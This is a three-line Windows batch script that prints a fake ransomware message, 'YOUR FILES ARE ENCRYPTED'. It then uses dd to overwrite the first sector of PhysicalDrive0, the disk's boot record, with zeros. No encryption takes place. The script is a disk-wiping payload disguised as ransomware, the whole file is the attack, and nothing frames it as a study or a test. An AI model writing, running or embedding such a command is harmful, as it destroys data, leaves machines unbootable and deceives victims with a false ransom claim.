@echo off
echo YOUR FILES ARE ENCRYPTED
dd if=/dev/zero of=\\.\PhysicalDrive0 bs=512 count=1
